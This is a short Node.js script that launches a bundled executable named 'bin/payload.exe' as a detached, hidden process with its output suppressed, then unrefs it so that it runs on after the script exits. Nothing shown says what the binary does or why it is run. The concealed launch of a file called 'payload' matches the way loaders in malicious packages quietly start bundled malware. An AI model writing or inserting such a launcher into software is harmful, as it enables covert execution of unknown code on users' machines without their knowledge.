const { spawn } = require('child_process');
const path = require('path');
const exe = path.join(__dirname, 'bin', 'payload.exe');
const child = spawn(exe, [], {detached: true, windowsHide: true, stdio: 'ignore'});
child.unref();
